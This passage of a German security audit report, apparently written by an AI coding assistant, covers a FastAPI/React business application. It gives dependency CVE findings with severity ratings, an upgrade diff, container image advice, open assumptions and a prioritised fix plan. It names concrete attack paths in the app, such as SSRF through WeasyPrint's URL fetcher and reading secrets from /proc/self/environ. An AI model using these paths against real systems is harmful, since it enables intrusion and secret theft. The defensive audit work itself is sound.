| #51 | **weasyprint 66.0** | CVE-2025-68616 (HIGH, SSRF via Redirect), CVE-2026-49452 (CSS-Injection, noch ohne Fix) | 68.0 / — | `pdf_service.py:1511,1516`, `logistics.py:200,1105`, `einvoice_generator.py:339` mit Default-`url_fetcher`. Erreichbar für jeden Mitarbeiter über #5 (Kundenname), für Admins zusätzlich über `logo_data`/`logo_url` in `pdf_service.py:405-408` und `templates/purchase_order.py:50-51` (`PUT /company-settings` ist Admin-only, `settings.py:48`). Das Upgrade schließt nur die Redirect-Variante; der eigentliche Fix ist #5. **Schwere: hoch, deckt sich mit #5.** |
| #52 | **pillow 11.3.0** (transitiv über weasyprint) | 19 CVEs, u. a. CVE-2026-25990 (PSD OOB-Write), CVE-2026-59199/59197 (Heap-OOB), CVE-2026-40192 (FITS-Bombe) | 12.3.0 | Nicht direkt importiert, aber WeasyPrint dekodiert jedes `<img>` mit Pillow. Über #5 kontrolliert ein Mitarbeiter (oder der Host hinter einer Logo-URL) die Bildbytes → Speicherkorruption erreichbar. **Schwere: hoch, solange #5 offen ist; danach mittel.** |
| #53 | **PyJWT 2.10.1** | CVE-2026-32597 (HIGH, `crit`-Header nicht geprüft) | 2.12.0 (→ 2.13.0) | `helpers/auth.py:61`. HS256 mit Server-Secret, Fälschung braucht weiter das Secret. JWK/JWKS-CVEs (48522-48526) unerreichbar (kein `PyJWKClient`). **Schwere: niedrig.** |
| #54 | **pymongo 4.5.0** (via motor 3.3.1) | CVE-2024-5629 (MODERATE, BSON-OOB-Read) | 4.6.3 | Jeder DB-Read; Exploit braucht eine kompromittierte MongoDB. motor 3.3.1 erlaubt `pymongo<5` → auf aktuelles 4.x heben ohne motor anzufassen. **Schwere: niedrig.** |
| #55 | **lxml 6.0.1** | CVE-2026-41066 (HIGH, XXE in `iterparse`) | 6.1.0 | Praktisch unerreichbar: nur `fromstring` auf selbst erzeugte RDF/XMP-Strings (`einvoice_generator.py:520-521`), kein Fremd-XML. Trotzdem heben. **Schwere: niedrig.** |
| #56 | **urllib3 2.5.0 / requests 2.32.5** | CVE-2025-66471/66418, CVE-2026-21441/44431, CVE-2026-25645 | 2.7.0 / 2.33.0 | Einziger Laufzeit-Nutzer ist `resend` → nur ausgehend zu api.resend.com. Braucht bösartigen Server oder Proxy. **Schwere: niedrig.** |

**Fix #49–#56** (ein Commit, danach `pytest` + PDF-Erzeugung manuell prüfen):

```diff
--- a/backend/requirements.txt
+++ b/backend/requirements.txt
-fastapi==0.110.1
-starlette==0.37.2
-python-multipart==0.0.20
-weasyprint==66.0
-pillow==11.3.0
-PyJWT==2.10.1
-pymongo==4.5.0
-lxml==6.0.1
-urllib3==2.5.0
-requests==2.32.5
+fastapi==<aktuell>          # zieht starlette>=1.3.1
+python-multipart==0.0.31
+weasyprint==68.0
+pillow==12.3.0
+PyJWT==2.13.0
+pymongo==<aktuelles 4.x>
+lxml==6.1.0
+urllib3==2.7.0
+requests==2.33.0
```

FastAPI 0.110 → aktuell ist ein größerer Sprung (Pydantic-v2-Details, `on_event` →
`lifespan`, `response_model`-Verhalten bei `None`). Vorher die ~90 Integrationstests
gegen die neue Version laufen lassen. **Aufwand: M.**

### D.2 Backend — installiert, aber ungenutzt (im Produktions-Image, da das Dockerfile die ganze `requirements.txt` installiert)

| # | Paket | Befund |
|---|---|---|
| #57 (niedrig) | `python-jose 3.5.0`, `passlib 1.7.4` | **Nirgends importiert** (Auth nutzt `bcrypt` + `PyJWT` direkt). Ziehen `ecdsa 0.19.1` (CVE-2024-23342 Minerva, **kein Fix**; CVE-2026-33936), `pyasn1 0.6.1` (5 DoS-CVEs), `rsa` mit. → entfernen. |
| | `cryptography 45.0.7` (9 CVEs), `zeep 4.3.2` (CVE-2026-58501), `boto3/botocore/s3transfer`, `pandas/numpy`, `PyPDF2 3.0.1` (CVE-2023-36464, nur Tests), `reportlab`, `qrcode`, `typer/rich/shellingham`, `xmlschema/elementpath`, `oauthlib/requests-oauthlib`, `jq`, `schedule`, `s5cmd`, `xmltodict` | Zur Laufzeit ungenutzt → entfernen; kleineres Image, weniger Scanner-Treffer. `reportlab`/`qrcode` sind laut CLAUDE.md §2 noch gelistet, im Code aber ohne Import — vor dem Entfernen `grep -r "reportlab\|qrcode" backend/` wiederholen. |
| | `black 25.1.0` (CVE-2026-32274), `pytest 8.4.2` (CVE-2025-71176), `Pygments`, `click 8.2.1` (CVE-2026-7246, `click.edit` ungenutzt), `flake8/mypy/isort` | Dev-Tooling im Prod-Image → `requirements-dev.txt`. |
| | `Brotli 1.1.0`, `fonttools 4.59.2`, `idna 3.10`, `python-dotenv 1.1.1` (CVE-2026-28684 nur `set_key`) | Transitiv, keine Angriffsfläche im Code. |

Sauber laut osv.dev: fastapi 0.110.1 selbst, uvicorn 0.25.0, h11 0.16.0, httpx 0.27.2,
pydantic 2.11.7, bcrypt 4.3.0, motor 3.3.1, resend 2.19.0, anyio 4.10.0.

**Aufwand #57:** S (Liste kürzen) + Testlauf.

### D.3 Frontend — `npm audit`: 38 Advisories (17 high, 10 moderate, 11 low, 0 critical) — **alle Build-/Dev-Zeit, nichts davon im Browser-Bundle**

- **Laufzeit-Bundle ist sauber:** axios 1.19.0, dompurify 3.4.13, react-router(-dom)
  7.18.2, lodash 4.18.1, react/react-dom 19.2.8, follow-redirects 1.16.0, form-data
  4.0.6, sonner 2.0.7 — null Treffer auf osv.dev.
- Alle Funde hängen unter **react-scripts 5.0.1** (CRA, unmaintained; npm schlägt als
  „Fix" `react-scripts@0.0.0` vor, also keinen): `webpack-dev-server 4.15.2` (6 GHSAs,
  nur Dev-Server), verschachteltes `postcss 7.0.39` unter `resolve-url-loader` (5 GHSAs;
  Root-postcss ist 8.5.25), `svgo 1.3.2` + `nth-check 1.0.2` (Build), `serialize-javascript`
  (terser/workbox, Build), `nanoid`, `fast-uri`, `js-yaml`, `bfj/jsonpath/underscore`,
  `express/body-parser/qs`, `sockjs/uuid`, `@eslint/plugin-kit` (Fix: eslint 9.39.5), `colord`.
- **#58 | niedrig | Abhängigkeiten (Frontend-Toolchain):** Realistische Abhilfe ist die
  Migration von CRA/CRACO auf **Vite** (Aufwand M); kurzfristig `eslint` auf 9.39.5 heben
  (räumt die zwei direkten Low-Findings). Kein akuter Handlungsbedarf für die Laufzeit.

### D.4 Container-Images (`backend/Dockerfile`, `frontend/Dockerfile`, Compose)

| # | Image | Befund |
|---|---|---|
| #59 (niedrig) | `node:20-alpine` (Build-Stage) | **Node 20 ist seit 2026-04-30 EOL** → `node:22-alpine`. Nicht im Laufzeit-Image. |
| | `python:3.11-slim` | Floating Tag, kein Digest; Python 3.11 bis 2027-10 unterstützt. OK. |
| | `nginx:alpine` | Floating Tag, Laufzeit-Image; ohne `--pull` beim Build bleibt ein alter lokaler Cache alt. |
| | `mongo:7.0` | MongoDB 7.0 am Ende des Support-Fensters (Aug 2026) → 8.0 einplanen. |
| | `caddy:2-alpine` | Floating Tag. |

Keines der fünf Images ist auf einen Digest gepinnt. Empfehlung: `docker compose build
--pull` in `deploy/README-Server.md` aufnehmen; Digest-Pins optional (Reproduzierbarkeit
vs. automatische Sicherheitsupdates — für einen kleinen Betrieb sind Floating-Tags mit
`--pull` das bessere Verhältnis).

**Aufwand #59:** S.

---

## E) Zu prüfen — Annahmen

Diese Punkte konnte ich aus dem Code nicht sicher belegen:

1. **Uvicorn-Access-Log tatsächlich aktiv** — aus dem Dockerfile-CMD geschlossen (kein
   `--no-access-log`); nicht am laufenden Container geprüft. Gegenprobe:
   `docker logs wawi_backend | grep 'token='`.
2. **`/proc/self/environ` im Container lesbar** — Standard-Docker: ja, gleicher User.
   Ob `backend/.env` im Image liegt, hängt von `.dockerignore` ab; `environ` reicht ohnehin.
3. **Resend und `\r\n` im Betreff** — Header-Injection auf SMTP-Ebene nicht testbar ohne echten Versand.
4. **ReDoS-Wirkung in MongoDB 7** — PCRE2 mit Match-Limits; nicht gemessen.
5. **Welche Compose-Datei auf dem öffentlichen Server läuft** — laut Antwort „Dev-Stack";
   wenn das `docker-compose.yml` ist, gilt #21 als kritisch.
6. **Ob das alte JWT-Secret aus der Historie irgendwo läuft** — Betreiber weiß es nicht;
   Rotation ist so oder so nötig.
7. **`perform_lager_pick`-Insert nach Teilentnahme** — bricht `insert_one` ab, sind die
   Quell-Lose schon reduziert (Warenverlust ohne Ziel-Item). Aus dem Code logisch, nicht reproduziert.
8. **`customer-files/{id}/copy`** — ob ein Mitarbeiter Dateien in fremde Kundenablagen
   kopieren kann, nicht geprüft.
9. **`process_scheduled_sends`** flippt alle offenen Positionen einer Frachtgruppe, auch
   nicht fällige (`logistics_service.py:629-633`) — vermutlich gewollt, nicht dokumentiert.
10. **AV-Verträge** mit Resend und Make.com — außerhalb des Codes.

---

## F) Nicht ausreichend geprüft

- **Laufzeitverhalten**: kein Test gegen ein laufendes System; alle Race Conditions und
  DoS-Aussagen sind aus dem Code abgeleitet, nicht reproduziert.
- **Frontend-Logik in der Breite**: ~150 Komponenten; geprüft wurden Auth, XSS-Senken,
  Downloads, Mail-Modale, Uploads und die leeren `catch`-Blöcke, nicht jede Seite.
- **Produktionsplan, Musterlager, Provisionen, Mahnwesen** fachlich nur oberflächlich
  (Autorisierung ja, Geschäftslogik nein).
- **`template_renderer` / Template-Bedingungen**: Escaping geprüft, Spiegelung
  Frontend↔Backend (CLAUDE.md §5.1) nicht verglichen.
- **Make.com-Szenarien selbst**: was dort mit den Daten passiert, liegt außerhalb des Repos.
- **Git-Historie über `backend/.env` hinaus**: nur nach `.env`, Resend-Mustern und
  Webhook-URLs gesucht; ältere Branches (`main-emergent`) nicht Datei für Datei durchsucht.
- **Node-Toolchain (CRA/react-scripts)**: Build-time-Abhängigkeiten nur per Audit-Tool, nicht manuell.

---

## G) Empfohlene Reihenfolge

**Sofort, bevor irgendetwas anderes passiert (alles S):**

1. **#2** Resend-Key rotieren, JWT-Secret neu setzen, Make.com-Webhooks neu erzeugen.
2. **#1** Registrierung hinter Admin, Rollen-Dropdown raus, Erst-Admin-Skript.
3. **#21** Prüfen, welche Compose-Datei öffentlich läuft; ggf. sofort auf Server-Stack.
4. **#19** PostHog entfernen, Badge-Remover entfernen.
5. **#9** `--no-access-log`, Logs auf dem Server einmal leeren (`docker compose … logs` rotieren).

**Quick Wins (S, je ein Commit):**

6. **#3 (Kern)** `is_active` prüfen, `require_admin`/`require_permission`, Passwort-Änderung.
7. **#23** Rate-Limit + Dummy-Hash + Mindestlänge.
8. **#8** Upload-Whitelist + Größe + PDF-only-Vorschau.
9. **#10** Destruktive Endpunkte an Berechtigungen hängen.
10. **#12**, **#14**, **#15**, **#16** Status-Guards, Wareneingang, Sammelbelege, Mail-Fehler als 502.
11. **#24**, **#25**, **#27**, **#28**, **#29**, **#40**, **#44** Konfiguration und Härtung.
12. **#22**, **#30**, **#36**, **#38** Admin-Schutz, Ordner, 401-Interceptor, Lost Update.
13. **#57**, **#59** Ungenutzte Pakete raus, `node:22-alpine`.

**Mittlere Umbauten (M):**

14. **#5** `url_fetcher` + Escaping in allen PDF-Templates (entschärft zugleich #51, #52).
15. **#49–#56** Abhängigkeiten heben, insbesondere fastapi/starlette/python-multipart (Multipart-DoS ohne Login).
16. **#4** + **#26** Pydantic-Modelle für alle `dict`-Bodies (schließt Mass Assignment und Operator-Injection gemeinsam).
17. **#11** Geschäftsregeln typisiert und Admin-only.
18. **#7** Mail-Empfänger an Belege binden. ✔ 2026-09-10
19. **#9** Download-Tokens statt Vollzugriffs-JWT in der URL.
20. **#13**, **#17**, **#31**, **#32**, **#33** Rechnungs-Statusautomat und Beträge.
21. **#20**, **#41** Pagination.
22. **#34**, **#35**, **#37** PDF-Reste, Denormalisierung, Backups.

**Große Umbauten (L):**

23. **#3 (Breite)** alle 306 Routen mit Berechtigungen versehen.
24. **#6** Transaktionen (Replica-Set) oder atomare Updates in allen Bestandspfaden.
25. **#18** + **#39** Lösch-/Anonymisierungs- und Auskunftskonzept. ✔ 2026-09-10
26. **#2 (Historie)** ✔ 2026-09-10 — und deutlich kleiner als hier angenommen: die `.env` lag allein in `main-emergent`. Kein `filter-repo`, kein Force-Push, keine Klone betroffen; der Branch ist gelöscht.
27. **#58** CRA → Vite (optional, räumt die Build-Toolchain auf).

Nach Freigabe eines Befunds („fix #7") setze ich ihn als eigenen Commit um, mit Test,
wo sinnvoll, und beschreibe, was sich am Verhalten ändert und was manuell zu prüfen ist.
